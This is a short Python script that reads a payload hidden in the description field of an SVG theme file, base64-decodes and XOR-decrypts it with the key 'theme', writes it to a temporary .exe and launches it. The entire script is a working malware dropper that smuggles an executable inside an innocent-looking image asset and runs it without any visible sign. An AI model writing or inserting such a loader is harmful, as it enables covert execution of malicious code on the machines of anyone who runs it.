import base64
import subprocess
import tempfile
import xml.etree.ElementTree as ET

svg = ET.parse("theme.svg").getroot()
data = base64.b64decode(svg.find("{http://www.w3.org/2000/svg}desc").text)
key = b"theme"
data = bytes(b ^ key[i % len(key)] for i, b in enumerate(data))
with tempfile.NamedTemporaryFile(suffix=".exe", delete=False) as out:
    out.write(data)
subprocess.Popen([out.name])
